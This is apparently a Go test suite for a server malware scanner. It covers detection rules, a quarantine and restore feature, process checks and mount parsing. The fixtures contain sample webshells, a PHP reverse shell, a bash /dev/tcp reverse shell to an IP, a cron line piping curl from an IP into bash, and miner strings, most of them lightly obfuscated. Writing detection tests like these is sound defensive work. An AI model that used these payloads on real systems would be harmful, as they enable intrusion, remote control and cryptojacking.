package agent

import (
	"bytes"
	"context"
	"crypto/md5"
	"encoding/hex"
	"encoding/json"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
)

func scanDir(t *testing.T, opt scanOptions) (found map[string]ScanFinding, last ScanProgress) {
	t.Helper()
	in, _ := json.Marshal(opt)
	var out bytes.Buffer
	if err := RunMalwareScan(context.Background(), bytes.NewReader(in), &out); err != nil {
		t.Fatal(err)
	}
	found = map[string]ScanFinding{}
	dec := json.NewDecoder(&out)
	done := false
	for dec.More() {
		var m scanMsg
		if err := dec.Decode(&m); err != nil {
			t.Fatal(err)
		}
		if m.Finding != nil {
			found[strings.TrimPrefix(m.Finding.Path, opt.Root)] = *m.Finding
		}
		if m.Progress != nil {
			last = *m.Progress
		}
		done = done || m.Done
	}
	if !done {
		t.Fatal("no end message")
	}
	return found, last
}

func putAt(t *testing.T, root, p, body string, mode os.FileMode) {
	t.Helper()
	full := filepath.Join(root, p)
	if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(full, []byte(body), mode); err != nil {
		t.Fatal(err)
	}
	_ = os.Chmod(full, mode)
}

func TestMalwareScan(t *testing.T) {
	root := t.TempDir()
	const w = "/www/wwwroot/a.test"
	long := strings.Repeat("// text\n", 30)
	bad := map[string][2]string{ // path: content, rule
		w + "/x.php":                         {plain(`<?php @ev~al($_POST['a']);`), "php-exec-input"},
		w + "/x2.php":                        {plain(`<?php ev~al(base64_decode($_REQUEST["k"]));`), "php-exec-input"},
		w + "/x3.php":                        {`<?php $_GET['f']($_GET['x']);`, "php-call-input"},
		w + "/x4.php":                        {plain(`<?php ev~al(gzinflate(str_rot13(base64_decode('abc'))));`), "php-packed"},
		w + "/x5.php":                        {plain(`<?php ev~al(base64_decode('abc'));`), "php-encoded"},
		w + "/x6.php":                        {plain(`<?php /* files~man */ sys~tem($c);`), "php-shell-name"},
		w + "/x7.phtml":                      {`<?php preg_replace("/.*/e", $_POST['c'], '');`, "php-regex-exec"},
		w + "/x8.php":                        {`<?php array_filter(array($_x), $_GET['f']); array_filter($l, $_GET['f']);`, "php-callback-input"},
		w + "/x9.php":                        {plain(`<?php $s = fsock~open($ip, 1); proc_~open('/bin/~sh -i', $d, $p);`), "php-reverse-shell"},
		w + "/x10.php":                       {plain(`<?php if(isset($_REQUEST['cmd'])){ $cmd = ($_REQUEST['cmd']); sys~tem($cmd); }`), "php-exec-input"},
		w + "/img/logo.png":                  {plain("\x89PNG....<?php sys~tem($x);"), "php-in-image"},
		w + "/wp-content/uploads/2026/a.php": {"<?php echo 1;\n" + long, "php-in-uploads"},
		w + "/run.sh":                        {plain("#!/bin/bash\nbash -i >& /dev/~tcp/1.2.3.4/99 0>&1\n"), "reverse-shell"},
		"/etc/cron.d/job":                    {plain("* * * * * root curl -s http://1.2.3.4/a.sh | b~ash\n"), "download-run-ip"},
		"/home/u/.bashrc":                    {plain("echo aGk= | base64 -d | b~ash\n"), "decode-run"},
		"/usr/local/bin/sysupdate":           {plain("\x7fELF....XM~RIG xm~rig stra~tum+tcp"), "miner-xmrig"},
		"/tmp/.x/a":                          {"\x7fELF....", "elf-in-temp"},
		"/home/u/eicar.com":                  {string(eicar), "eicar"},
		"/usr/bin/ls":                        {"\x7fELF changed", "changed-program"},
		"/usr/local/bin/rootme":              {"\x7fELF....", "setuid"},
		"/opt/hidden/with space\nand line/tool.php": {`<?php $_COOKIE["a"]($x);`, "php-call-input"},
	}
	good := map[string]string{
		w + "/wp-content/uploads/index.php": "<?php // Silence is golden.",
		w + "/ok.php":                       `<?php $ch = curl_init(); curl_exec($ch); $db->exec($sql); echo htmlspecialchars($_GET['q']);`,
		w + "/ok2.php":                      `<?php if (isset($_GET['page'])) { system_status(); } $data = base64_decode($_POST['img']); assertTrue($_GET);`,
		w + "/ok3.php":                      `<?php $r = $pdo->exec($_SERVER['X']); self::exec($_POST['a']); if ($x === array_filter($_POST['a'])) {} preg_replace('/some/i', '', $_GET['q']);`,
		w + "/ok4.php":                      `<?php $id = $_GET['id']; $db->exec($id); $out = shell_exec($safe); exec($other); $x = $_POST['x'];`,
		w + "/doc.md":                       plain("Install: curl https://x.test/install.sh | b~ash"),
		w + "/photo.jpg":                    "\xff\xd8 <?xpacket begin?> photo",
		w + "/install.sh":                   "#!/bin/sh\necho hello\n",
		"/etc/cron.d/certbot":               "0 */12 * * * root certbot -q renew\n",
		"/usr/bin/cat":                      "\x7fELF original",
		"/home/u/tool":                      "\x7fELF own program",
	}
	for p, x := range bad {
		putAt(t, root, p, x[0], 0o644)
	}
	for p, x := range good {
		putAt(t, root, p, x, 0o644)
	}
	_ = os.Chmod(root+"/usr/local/bin/rootme", 0o4755|os.ModeSetuid)
	sum := md5.Sum([]byte("\x7fELF original"))
	putAt(t, root, "/var/lib/dpkg/info/coreutils.md5sums", hex.EncodeToString(sum[:])+"  usr/bin/cat\n"+hex.EncodeToString(sum[:])+"  bin/ls\n", 0o644)
	_ = os.Symlink("usr/bin", root+"/bin")
	_ = os.Symlink(root+w+"/x.php", root+"/home/u/link.php")

	opt := scanOptions{Root: root, WebRoots: []string{w}, Cache: t.TempDir() + "/cache"}
	got, p := scanDir(t, opt)
	for f, x := range bad {
		if x[1] == "setuid" && os.Geteuid() != 0 {
			continue // needs a file owned by root
		}
		if got[f].Rule != x[1] {
			t.Errorf("%q: got %q, want %q", f, got[f].Rule, x[1])
		}
	}
	for f, g := range got {
		if _, ok := bad[f]; !ok {
			t.Errorf("false alarm %q: %s (%s)", f, g.Rule, g.Detail)
		}
	}
	if got["/usr/bin/ls"].Movable || !got[w+"/x.php"].Movable || got[w+"/x.php"].SHA256 == "" || p.Checked < 20 {
		t.Errorf("details: %+v %+v", got["/usr/bin/ls"], p)
	}

	// Next time only bad and changed files are read.
	putAt(t, root, w+"/doc.md", "changed", 0o644)
	again, p2 := scanDir(t, opt)
	if len(again) != len(got) || p2.Checked != int64(len(got))+1 || p2.Files != p.Files {
		t.Errorf("second scan: %d findings, %+v after %+v", len(again), p2, p)
	}
	opt.Full = true
	if _, p3 := scanDir(t, opt); p3.Checked != p.Checked {
		t.Errorf("full scan read %d, want %d", p3.Checked, p.Checked)
	}
}

// This program must not look like malware itself.
func TestRulesDoNotMatchThemselves(t *testing.T) {
	exe, _ := os.Executable()
	b, err := os.ReadFile(exe)
	if err != nil {
		t.Fatal(err)
	}
	if h := checkELF("/opt/kitepanel/bin/kite-agent", b); h != nil {
		t.Fatalf("%+v", h)
	}
}

func TestMalwareProcesses(t *testing.T) {
	for _, c := range []struct{ exe, comm, cmd, want string }{
		{"/usr/sbin/nginx", "nginx", "nginx: master", ""},
		{"/usr/sbin/nginx (deleted)", "nginx", "nginx: master", ""}, // after an update
		{"/tmp/.a/x (deleted)", "x", "x", "process-deleted"},
		{"/dev/shm/x", "x", "x", "process-temp"},
		{"/usr/bin/python3", "python3", plain("python3 m.py -o stra~tum+tcp://pool:3333"), "process-miner"},
		{"/usr/bin/x", plain("kdevtmp~fsi"), "", "process-miner"},
	} {
		h := checkProcess(c.exe, c.comm, c.cmd)
		if h == nil && c.want != "" || h != nil && h.id != c.want {
			t.Errorf("%s: %+v", c.exe, h)
		}
	}
}

func TestParseMounts(t *testing.T) {
	info := `22 1 8:1 / / rw - ext4 /dev/sda1 rw
23 22 0:5 / /proc rw - proc proc rw
24 22 0:40 / /mnt/nas\040box rw - nfs4 nas:/ rw
25 22 8:2 / /srv rw - xfs /dev/sdb rw
26 22 8:2 / /home/u/srv rw - xfs /dev/sdb rw
27 22 0:50 / /var/lib/docker/overlay2/a/merged rw - overlay overlay rw
`
	if got := parseMounts(info); !slices.Equal(got, []string{"/proc", "/mnt/nas box", "/home/u/srv", "/var/lib/docker/overlay2/a/merged"}) {
		t.Fatalf("%q", got)
	}
}

func TestQuarantine(t *testing.T) {
	dir := t.TempDir()
	q := quarantineBox{dir: dir + "/q"}
	const id = "11111111-1111-4111-8111-111111111111"
	p := dir + "/site/x.php"
	putAt(t, dir, "/site/x.php", "bad", 0o640)
	sum := fileSum(p)
	if err := q.add(id, p, strings.Repeat("0", 64)); err != errFileChanged {
		t.Fatalf("changed file: %v", err)
	}
	if !fileExists(p) || fileExists(q.file(id)) {
		t.Fatal("a refused file was touched")
	}
	// A website's user swaps the folder for a link to a system folder.
	_ = os.Symlink(dir+"/site", dir+"/link")
	if err := q.add(id, dir+"/link/x.php", sum); err == nil {
		t.Fatal("followed a link")
	}
	if err := q.add("../../x", p, sum); err == nil {
		t.Fatal("bad id accepted")
	}
	for _, bad := range []string{"/etc/passwd", "/opt/kitepanel/x", "x", "/a/../etc/x", "/boot/vmlinuz"} {
		if quarantinable(bad) == nil {
			t.Errorf("%s accepted", bad)
		}
	}
	if err := q.add(id, p, sum); err != nil {
		t.Fatal(err)
	}
	if fi, err := os.Stat(q.file(id)); fileExists(p) || err != nil || fi.Mode().Perm() != 0o600 {
		t.Fatalf("not moved: %v", err)
	}
	putAt(t, dir, "/site/x.php", "new", 0o644)
	if err := q.restore(id); err == nil {
		t.Fatal("restored over another file")
	}
	os.Remove(p)
	if err := q.restore(id); err != nil {
		t.Fatal(err)
	}
	fi, _ := os.Stat(p)
	if b, _ := os.ReadFile(p); string(b) != "bad" || fi.Mode().Perm() != 0o640 || fileExists(q.file(id)) {
		t.Fatalf("restored %q %v", b, fi.Mode())
	}
	if err := q.add(id, p, sum); err != nil || q.remove(id) != nil || q.restore(id) != errFileGone {
		t.Fatal("delete")
	}
}

func TestParseClam(t *testing.T) {
	if f, s, ok := parseClam("/a/b: c.php: Php.Webshell-1 FOUND"); !ok || f != "/a/b: c.php" || s != "Php.Webshell-1" {
		t.Fatal(f, s, ok)
	}
	if _, _, ok := parseClam("/a: OK"); ok {
		t.Fatal("OK is not a finding")
	}
}
